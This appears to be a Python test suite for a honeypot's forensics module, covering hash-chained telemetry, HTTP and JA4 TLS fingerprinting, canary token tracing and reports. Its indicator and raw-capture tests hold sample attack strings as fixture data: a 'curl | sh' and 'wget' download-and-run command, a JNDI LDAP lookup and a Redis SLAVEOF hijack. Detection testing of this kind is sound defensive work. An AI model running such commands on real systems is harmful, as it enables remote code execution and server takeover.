"""Lebel's forensics: the telemetry hash chain, connection sessions, header-order and TLS (JA4) fingerprints,
indicators in payloads, {trace} canaries, live framework tagging, TCP traits, raw capture, and the report."""

import base64
import gzip
import json
import shutil
import socket
import ssl
import subprocess
import sys
import time
import unittest
from pathlib import Path

from fletch.lebel import forensics as F
from fletch.lebel.cli import main as lebel
from fletch.lebel.intel import LiveIntel
from fletch.lebel.lint import lint
from fletch.lebel.profile import load_hive, trace_id
from fletch.lebel.report import format_report, summarize
from fletch.lebel.telemetry import Telemetry, verify

from helpers import DATA
from test_lebel import CANARY, HTTP, Live, Tmp, http, wait_for

FIXTURES = Path(__file__).resolve().parent / "data" / "lebel"
# Computed by the independent ja4plus library (BSD 3-Clause) on the same captured bytes.
JA4 = {
    "hello_openssl.bin": ("t13d311000_e8f1e7e78f70_1f22a2ca17c4", "ops.example", None),
    "hello_python_ssl.bin": ("t13d171100_ab0a1bf427ad_8e6e362c5eac", "py.example", None),
    "hello_requests_ip.bin": ("t13i1711h1_ab0a1bf427ad_882d495ac381", None, ["http/1.1"]),
    "hello_node.bin": ("t13d521100_b262b3658495_8e6e362c5eac", "node.example", None),
    "hello_go.bin": ("t13d131000_f57a46bbacb6_e7c285222651", "go.example", None),
}
REDIS = '''schema = 2
kind = "tcp"
name = "{name}"
port = 0
framing = "resp"
[[reply]]
match = "GET"
bulk = "AKIA{{trace}}"
event = "hit"
[[reply]]
match = "AUTH"
send = "-ERR invalid password\\r\\n"
secret = true
[[reply]]
match = "*"
send = "+OK\\r\\n"
{extra}'''
TOKEN = '''[[route]]
path = "/token"
type = "application/json"
event = "hit"
body = '{"token":"svc-{trace}"}'
'''


def parse(raw: bytes) -> dict:
    """client_hello() on a captured record (header included)."""
    import asyncio
    pos = [5]

    async def read(n):
        out = raw[pos[0]:pos[0] + n]
        pos[0] += n
        return out
    hs, _ = asyncio.run(F.read_hello(read, raw[:5]))
    return F.client_hello(hs)


def make_cert(folder: Path) -> bool:
    if not shutil.which("openssl"):
        return False
    r = subprocess.run(["openssl", "req", "-x509", "-newkey", "rsa:2048", "-nodes", "-keyout", str(folder / "k.pem"),
                        "-out", str(folder / "c.pem"), "-days", "2", "-subj", "/CN=api.internal"],
                       capture_output=True)
    return r.returncode == 0


def tls_client() -> ssl.SSLContext:
    ctx = ssl.create_default_context()
    ctx.check_hostname, ctx.verify_mode = False, ssl.CERT_NONE
    return ctx


class Chain(Tmp):
    def lines(self, name="t.jsonl"):
        return (self.tmp / name).read_text().splitlines()

    def test_every_line_links_to_the_one_before_and_an_edit_breaks_it_there(self):
        t = Telemetry(self.tmp / "t.jsonl", hive="h")
        for i in range(6):
            t.write(event="probe", src="1.2.3.4", n=i)
        res = verify([self.tmp / "t.jsonl"])
        self.assertTrue(res["ok"])
        self.assertEqual(res["chained"], 6)
        self.assertEqual(json.loads(self.lines()[0])["prev"], "0" * 16)
        lines = self.lines()
        lines[2] = lines[2].replace('"n": 2', '"n": 9')
        (self.tmp / "t.jsonl").write_text("\n".join(lines) + "\n")
        res = verify([self.tmp / "t.jsonl"])
        self.assertFalse(res["ok"])
        self.assertEqual(res["break"]["line"], 4)  # the line after the edited one no longer follows it

    def test_a_removed_line_breaks_the_chain(self):
        t = Telemetry(self.tmp / "t.jsonl", hive="h")
        for i in range(4):
            t.write(event="probe", src="a", n=i)
        lines = self.lines()
        (self.tmp / "t.jsonl").write_text("\n".join(lines[:1] + lines[2:]) + "\n")
        self.assertFalse(verify([self.tmp / "t.jsonl"])["ok"])

    def test_the_chain_continues_across_a_restart_and_a_rotation(self):
        t = Telemetry(self.tmp / "t.jsonl", hive="h")
        t.write(event="probe", src="a")
        Telemetry(self.tmp / "t.jsonl", hive="h").write(event="probe", src="b")  # a restart reads the last line
        (self.tmp / "t.jsonl").rename(self.tmp / "t.1.jsonl")
        with open(self.tmp / "t.1.jsonl", "rb") as f, gzip.open(self.tmp / "t.1.jsonl.gz", "wb") as g:
            g.write(f.read())
        t2 = Telemetry(self.tmp / "t.1.jsonl", hive="h")
        t2.path = str(self.tmp / "t.jsonl")  # what an in-process rotation looks like: same writer, new file
        t2.write(event="probe", src="c")
        both = verify([self.tmp / "t.1.jsonl.gz", self.tmp / "t.jsonl"])
        self.assertTrue(both["ok"], both)
        self.assertEqual(both["chained"], 3)
        alone = verify([self.tmp / "t.jsonl"])
        self.assertTrue(alone["ok"])
        self.assertNotEqual(alone["starts_from"], "0" * 16)  # it says it continues an earlier file

    def test_capped_and_count_lines_are_chained_too(self):
        t = Telemetry(self.tmp / "t.jsonl", cap_bytes=600, hive="h")
        for i in range(20):
            t.write(event="probe", src="a", n=i)
        t.write(event="up", decoy="x")
        t.flush(counts=True)
        events = [json.loads(x)["event"] for x in self.lines()]
        self.assertIn("telemetry_capped", events)
        self.assertIn("count", events)
        self.assertTrue(verify([self.tmp / "t.jsonl"])["ok"])

    def test_a_line_cut_short_by_a_crash_stays_in_the_chain(self):
        Telemetry(self.tmp / "t.jsonl", hive="h").write(event="probe", src="a")
        with open(self.tmp / "t.jsonl", "a") as f:
            f.write('{"ts": "2026-12-13T00:00:00.000Z", "event": "pro')  # the crash
        Telemetry(self.tmp / "t.jsonl", hive="h").write(event="probe", src="b")
        res = verify([self.tmp / "t.jsonl"])
        self.assertTrue(res["ok"], res)
        self.assertEqual(res["damaged"], 1)
        self.assertEqual(json.loads(self.lines()[-1])["src"], "b")  # written on a line of its own

    def test_verify_command_exit_codes(self):
        t = Telemetry(self.tmp / "t.jsonl", hive="h")
        t.write(event="probe", src="a")
        t.write(event="probe", src="b")
        self.assertEqual(lebel(["verify", str(self.tmp / "t.jsonl")]), 0)
        lines = self.lines()
        (self.tmp / "t.jsonl").write_text(lines[1] + "\n" + lines[0] + "\n")
        self.assertEqual(lebel(["verify", str(self.tmp / "t.jsonl")]), 1)
        self.assertEqual(lebel(["verify", str(self.tmp / "missing.jsonl")]), 2)


class HttpClients(unittest.TestCase):
    # header names exactly as each client sent them on 2026-12-13
    ORDERS = {
        "curl": ["Host", "User-Agent", "Accept"],
        "wget": ["Host", "User-Agent", "Accept", "Accept-Encoding", "Connection"],
        "python-urllib": ["Accept-Encoding", "Host", "User-Agent", "Connection"],
        "python-requests": ["Host", "User-Agent", "Accept-Encoding", "Accept", "Connection"],
        "python-httpx": ["Host", "Accept", "Accept-Encoding", "Connection", "User-Agent"],
        "python-aiohttp": ["Host", "Accept", "Accept-Encoding", "User-Agent"],
        "node-fetch": ["host", "connection", "accept", "accept-language", "sec-fetch-mode", "user-agent",
                       "accept-encoding"],
        "node-http": ["Host", "Connection"],
        "go-net/http": ["Host", "User-Agent", "Accept-Encoding"],
    }
    CHROME = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36"

    def test_each_captured_default_order_gets_its_label(self):
        for lib, names in self.ORDERS.items():
            with self.subTest(lib):
                self.assertEqual(F.http_client(names, {})["client"], lib)

    def test_extra_headers_do_not_change_the_label(self):
        names = ["Host", "User-Agent", "Accept-Encoding", "Accept", "Connection", "X-Api-Key", "Content-Length"]
        self.assertEqual(F.http_client(names, {})["client"], "python-requests")

    def test_a_browser_user_agent_on_a_library_order_is_flagged(self):
        out = F.http_client(self.ORDERS["python-requests"], {"user-agent": self.CHROME})
        self.assertIn("python-requests", out["ua_mismatch"])
        real = ["Host", "Connection", "User-Agent", "Accept", "Accept-Encoding", "Accept-Language"]
        self.assertNotIn("ua_mismatch", F.http_client(real, {"user-agent": self.CHROME, "accept-language": "en"}))
        no_lang = F.http_client(["Host", "Accept", "User-Agent", "X-A"], {"user-agent": self.CHROME})
        self.assertEqual(no_lang["ua_mismatch"], "no Accept-Language")

    def test_headless_chrome_and_lowercase_names(self):
        out = F.http_client(self.ORDERS["node-fetch"], {"user-agent": "Mozilla/5.0 HeadlessChrome/131"})
        self.assertTrue(out["headless"])
        self.assertEqual(out["hcase"], "lower")

    def test_the_hash_groups_identical_orders_only(self):
        a = F.http_client(self.ORDERS["curl"], {})["hfp"]
        self.assertEqual(a, F.http_client(list(self.ORDERS["curl"]), {})["hfp"])
        self.assertNotEqual(a, F.http_client(self.ORDERS["wget"], {})["hfp"])


class Indicators(unittest.TestCase):
    def test_urls_addresses_and_domains_in_a_payload(self):
        cmd = base64.b64encode(b"curl -s http://198.51.100.23/x.sh | sh; wget evil-cdn.example.net/a")
        out = F.iocs([b"next=http://203.0.113.9/cb", b"cmd=echo " + cmd + b"|base64 -d|sh"])
        self.assertIn("http://203.0.113.9/cb", out["urls"])
        self.assertIn("http://198.51.100.23/x.sh", out["urls"])
        self.assertIn("evil-cdn.example.net", out["domains"])
        self.assertEqual(out["decoded_base64"], 1)

    def test_hash_mode_drops_queries_even_encoded_and_userinfo_always(self):
        raw = [b"x=http://203.0.113.9/cb%3Ftoken%3Dabc&y=http://u:pw@evil.example.org/a?k=1"]
        self.assertEqual(F.iocs(raw)["urls"], ["http://203.0.113.9/cb", "http://evil.example.org/a"])
        plain = F.iocs(raw, keep_query=True)["urls"]
        self.assertTrue(any("token" in u for u in plain))
        self.assertFalse(any("pw@" in u for u in plain))

    def test_file_names_versions_and_paths_are_not_indicators(self):
        out = F.iocs([b"get index.php and config.bak; Chrome/120.0.0.0 v1.2.3"], [b"/admin/backup.tar.gz"])
        self.assertEqual(out, {})

    def test_jndi_lookup_and_redis_replication_target(self):
        self.assertEqual(F.iocs([b"${jndi:ldap://198.51.100.5:1389/a}"])["ips"], ["198.51.100.5"])
        self.assertEqual(F.iocs([b"203.0.113.7 6379"])["ips"], ["203.0.113.7"])

    def test_shallow_text_is_read_for_urls_and_addresses_only(self):
        out = F.iocs([], [b"/x/evil.example.com/ http://198.51.100.1/a 192.0.2.5"])
        self.assertNotIn("domains", out)
        self.assertIn("192.0.2.5", out["ips"])


class Tls(unittest.TestCase):
    def test_ja4_matches_the_reference_on_captured_hellos(self):
        for name, (ja4, sni, alpn) in JA4.items():
            with self.subTest(name):
                out = parse((FIXTURES / name).read_bytes())
                self.assertEqual(out["ja4"], ja4)
                self.assertEqual(out.get("sni"), sni)
                self.assertEqual(out.get("alpn"), alpn)

    def test_a_hello_split_across_two_records(self):
        raw = (FIXTURES / "hello_go.bin").read_bytes()
        body = raw[5:]
        split = raw[:3] + (100).to_bytes(2, "big") + body[:100] + raw[:3] + (len(body) - 100).to_bytes(2, "big") \
            + body[100:]
        self.assertEqual(parse(split)["ja4"], JA4["hello_go.bin"][0])

    def test_grease_is_ignored(self):
        self.assertTrue(F.is_grease(0x0A0A) and F.is_grease(0xFAFA))
        self.assertFalse(F.is_grease(0x0A1A) or F.is_grease(0x1301))

    def test_garbage_is_refused(self):
        with self.assertRaises(F.HelloError):
            F.hello_length(b"\x16\x09\x00\x00\x10")
        with self.assertRaises(F.HelloError):
            F.client_hello(b"\x01\x00\x00\x10\x03\x03")


class Cadence(unittest.TestCase):
    def test_labels(self):
        self.assertEqual(F.cadence([0.01, 0.02, 0.01, 0.03, 0.02])["label"], "machine-speed")
        self.assertEqual(F.cadence([5.0, 5.1, 4.9, 5.0, 5.05])["label"], "fixed-interval")
        self.assertEqual(F.cadence([2.0, 14.0, 6.5, 31.0, 3.2])["label"], "deliberative")
        self.assertEqual(F.cadence([1.0, 2.0]), {})

    def test_os_hint(self):
        self.assertEqual(F.os_hint(False, 8), "windows")
        self.assertEqual(F.os_hint(True, 7), "linux")
        self.assertEqual(F.os_hint(True, 6), "macos/ios")
        self.assertEqual(F.os_hint(True, 10), "")


class Traces(Tmp):
    def test_trace_values_are_stable_per_place_and_follow_the_ids_case(self):
        self.assertEqual(trace_id("ABCDEF12", "api", "route /t"), trace_id("ABCDEF12", "api", "route /t"))
        self.assertNotEqual(trace_id("ABCDEF12", "api", "route /t"), trace_id("ABCDEF12", "api", "route /u"))
        self.assertTrue(trace_id("ABCDEF12", "a", "x")[8:].isupper())
        self.assertTrue(trace_id("abcdef12", "a", "x")[8:].islower())
        hive = load_hive(self.hive_dir({"a.toml": HTTP.format(name="a", extra=TOKEN)}), canary=CANARY)
        (tid, where), = hive.profiles[0].traces.items()
        self.assertEqual(where, "route /token")
        self.assertIn(tid, hive.known_canaries)

    def test_a_stolen_token_used_at_another_decoy_names_its_origin(self):
        h = self.live({"a.toml": HTTP.format(name="api", extra=TOKEN), "r.toml": REDIS.format(name="redis", extra="")})
        body = http(h.port("api"), b"GET /token HTTP/1.1\r\nHost: x\r\nConnection: close\r\n\r\n")
        token = json.loads(body.split(b"\r\n\r\n", 1)[1])["token"].removeprefix("svc-")
        with socket.create_connection(("127.0.0.1", h.port("redis"))) as s:
            s.sendall(f"*2\r\n$4\r\nAUTH\r\n${len(token)}\r\n{token}\r\n".encode())
            s.recv(100)
        auth = base64.b64encode(f"admin:{token}".encode())
        http(h.port("api"), b"GET /admin HTTP/1.1\r\nHost: x\r\nAuthorization: Basic " + auth +
             b"\r\nConnection: close\r\n\r\n")
        h.close()
        hits = [e for e in self.events() if e.get("canary_seen")]
        at_redis = next(e for e in hits if e["decoy"] == "redis")
        self.assertEqual(at_redis["leaked_from"], ["api: route /token"])
        self.assertTrue(at_redis["cross_decoy"])
        via_basic = next(e for e in hits if e.get("path") == "/admin")  # base64 on the wire, still recognised
        self.assertEqual(via_basic["event"], "hit")
        self.assertNotIn("cross_decoy", via_basic)
        report = format_report(summarize([self.tmp / "t.jsonl"]))
        self.assertIn("taken from api: route /token", report)
        self.assertIn("[CROSS-DECOY]", report)


class Sessions(Tmp):
    def test_connect_only_keepalive_gaps_and_header_fingerprint(self):
        h = self.live({"a.toml": HTTP.format(name="api", extra="")})
        socket.create_connection(("127.0.0.1", h.port("api"))).close()
        with socket.create_connection(("127.0.0.1", h.port("api"))) as s:
            for i in range(2):
                s.sendall(b"GET / HTTP/1.1\r\nHost: x\r\nUser-Agent: Mozilla/5.0 (X11; Linux x86_64) Gecko/2010 "
                          b"Firefox/133.0\r\nAccept: */*\r\n\r\n")
                s.recv(4096)
                time.sleep(0.15)
        h.close()
        ev = self.events()
        sessions = [e for e in ev if e["event"] == "session"]
        self.assertEqual(sorted(e["requests"] for e in sessions), [0, 2])
        two = next(e for e in sessions if e["requests"] == 2)
        self.assertGreaterEqual(two["gaps_ms"][0], 100)
        self.assertGreater(two["bytes_in"], 0)
        reqs = [e for e in ev if e.get("path") == "/"]
        self.assertEqual(reqs[0]["cid"], reqs[1]["cid"])
        self.assertIn("hdr_order", reqs[0])
        self.assertNotIn("hdr_order", reqs[1])  # once per connection
        self.assertEqual(reqs[0]["client"], "curl")  # Host, User-Agent, Accept: curl's order
        self.assertEqual(reqs[0]["ua_mismatch"], "curl header order")
        summary = summarize([self.tmp / "t.jsonl"])
        self.assertEqual(summary["sessions"]["connect_only"], 1)
        self.assertEqual(summary["touches"], 3)  # the empty connection counts as a touch

    @unittest.skipUnless(F.TCP_INFO, "TCP_INFO is Linux only")
    def test_tcp_traits_on_the_first_line(self):
        h = self.live({"a.toml": HTTP.format(name="api", extra="")})
        http(h.port("api"), b"GET / HTTP/1.1\r\nHost: x\r\nConnection: close\r\n\r\n")
        h.close()
        tcp = next(e for e in self.events() if e.get("path") == "/")["tcp"]
        self.assertIn("rtt_ms", tcp)
        self.assertGreater(tcp["mss"], 0)

    def test_tls_on_plain_decoys_records_ja4_and_sni(self):
        h = self.live({"a.toml": HTTP.format(name="api", extra=""), "r.toml": REDIS.format(name="redis", extra="")})
        for name in ("api", "redis"):
            with socket.create_connection(("127.0.0.1", h.port(name)), timeout=3) as s:
                try:
                    tls_client().wrap_socket(s, server_hostname=f"{name}.corp.example")
                except (ssl.SSLError, OSError):
                    pass
        h.close()
        tls = {e["decoy"]: e["tls"] for e in self.events() if "tls" in e}
        self.assertEqual(tls["api"]["sni"], "api.corp.example")
        self.assertEqual(tls["redis"]["sni"], "redis.corp.example")
        self.assertRegex(tls["api"]["ja4"], r"^t1[23]d\d{4}")


class TlsDecoy(Tmp):
    def setUp(self):
        super().setUp()
        if not make_cert(self.tmp):
            self.skipTest("openssl is not available to make a test certificate")

    def test_https_requests_are_served_and_fingerprinted(self):
        tls = '[tls]\ncert = "../c.pem"\nkey = "../k.pem"\n'
        h = self.live({"a.toml": HTTP.format(name="kube", extra="").replace('banner = "nginx/1.18.0"\n',
                                                                             'banner = "nginx/1.18.0"\n' + tls)})
        with socket.create_connection(("127.0.0.1", h.port("kube")), timeout=3) as raw:
            with tls_client().wrap_socket(raw, server_hostname="kube.corp.example") as s:
                for _ in range(2):
                    s.sendall(b"GET / HTTP/1.1\r\nHost: x\r\n\r\n")
                    got = b""
                    while b"home" not in got:
                        got += s.recv(4096)
        plain = http(h.port("kube"), b"GET / HTTP/1.1\r\nHost: x\r\n\r\n")
        h.close()
        self.assertIn(b"speaking plain HTTP to an SSL-enabled server port", plain)
        ev = [e for e in self.events() if e.get("decoy") == "kube"]
        first = next(e for e in ev if e.get("path") == "/")
        self.assertEqual(first["tls"]["sni"], "kube.corp.example")
        self.assertRegex(first["tls"]["ja4"], r"^t1[23]d")
        self.assertEqual(sum(1 for e in ev if e.get("path") == "/"), 2)
        self.assertTrue(any(e.get("error") == "plain HTTP on a TLS port" for e in ev))


class Intel(Tmp):
    def test_live_matching_on_the_pinned_set(self):
        intel = LiveIntel(DATA)
        self.assertTrue(intel)
        ua = intel.match(ua="artex-pentest/1.0")
        self.assertEqual(ua[0]["fw"], "artex")
        self.assertEqual(intel.match(header_names=["X-ARTX-KEY"])[0]["type"], "http_header")
        self.assertEqual(intel.match(ua="Mozilla/5.0 (Windows NT 10.0)"), [])

    def test_a_tagged_line_is_written_at_once(self):
        d = self.hive_dir({"a.toml": HTTP.format(name="api", extra="")})
        h = Live(load_hive(d, log=str(self.tmp / "t.jsonl"), canary=CANARY, intel=str(DATA)))
        self.addCleanup(h.close)
        http(h.port("api"), b"GET / HTTP/1.1\r\nHost: x\r\nUser-Agent: artex-pentest/1.0\r\nConnection: close\r\n\r\n")
        self.assertTrue(wait_for(lambda: any(e.get("intel") for e in self.events()), 0.15))  # under the batch delay
        h.close()
        self.assertIn("artex", format_report(summarize([self.tmp / "t.jsonl"])))

    def test_lint_warns_when_the_set_is_missing(self):
        d = self.hive_dir({"a.toml": HTTP.format(name="a", extra="")})
        found = lint(load_hive(d, canary=CANARY, intel=str(self.tmp / "nowhere")))
        self.assertTrue(any(f.level == "warn" and "intel" in f.message for f in found))


class RawCapture(Tmp):
    def test_refused_unless_plain_secrets(self):
        d = self.hive_dir({"r.toml": REDIS.format(name="r", extra="[capture]\nraw_bytes = 512\n")})
        self.assertTrue(any(f.level == "error" and "raw_bytes" in f.message
                            for f in lint(load_hive(d, canary=CANARY))))

    def test_first_bytes_go_to_a_chained_sidecar_named_by_the_session_line(self):
        h = self.live({"r.toml": REDIS.format(name="r", extra='[capture]\nsecrets = "plain"\nraw_bytes = 16\n')})
        with socket.create_connection(("127.0.0.1", h.port("r"))) as s:
            s.sendall(b"PING\r\nSLAVEOF 203.0.113.7 6379\r\n")
            s.recv(100)
            time.sleep(0.1)
        h.close()
        session = next(e for e in self.events() if e["event"] == "session")
        side = self.tmp / "t.raw.jsonl"
        raw = json.loads(side.read_text().splitlines()[0])
        data = base64.b64decode(raw["data_b64"])
        self.assertEqual(data, b"PING\r\nSLAVEOF 20")  # the first 16 bytes, verbatim
        self.assertEqual(session["raw_sha256"], raw["raw_sha256"])
        self.assertTrue(verify([side])["ok"])
        slaveof = next(e for e in self.events() if e.get("verb") == "SLAVEOF")
        self.assertEqual(slaveof["iocs"]["ips"], ["203.0.113.7"])


class Report(Tmp):
    def test_a_line_counts_once_per_framework_however_many_indicators_match(self):
        t = Telemetry(self.tmp / "t.jsonl", hive="h")
        for _ in range(2):
            t.write(event="recon", decoy="d", src="1.2.3.4", intel=[
                {"fw": "neurosploit", "type": "user_agent", "value": "NeuroSploit/4.4.3", "conf": "high"},
                {"fw": "neurosploit", "type": "http_header", "value": "X-NeuroSploit-Scan", "conf": "high"}])
        fw = summarize([self.tmp / "t.jsonl"])["frameworks"][0]
        self.assertEqual((fw["framework"], fw["lines"]), ("neurosploit", 2))
        self.assertEqual(len(fw["indicators"]), 2)

    def test_rhythm_disguise_and_chain_head_in_the_report(self):
        h = self.live({"a.toml": HTTP.format(name="api", extra="")})
        req = (b"GET /p HTTP/1.1\r\nHost: x\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
               b"AppleWebKit/537.36 Chrome/131.0 Safari/537.36\r\nAccept-Encoding: gzip, deflate\r\nAccept: */*\r\n"
               b"Connection: close\r\n\r\n")
        for _ in range(6):
            http(h.port("api"), req)
        h.close()
        text = format_report(summarize([self.tmp / "t.jsonl"]))
        self.assertIn("Telemetry chain intact", text)
        self.assertIn("head sha256", text)
        self.assertIn("Disguised clients", text)
        self.assertIn("Request rhythm", text)
        self.assertIn("HTTP clients (header order)", text)


if __name__ == "__main__":
    unittest.main()
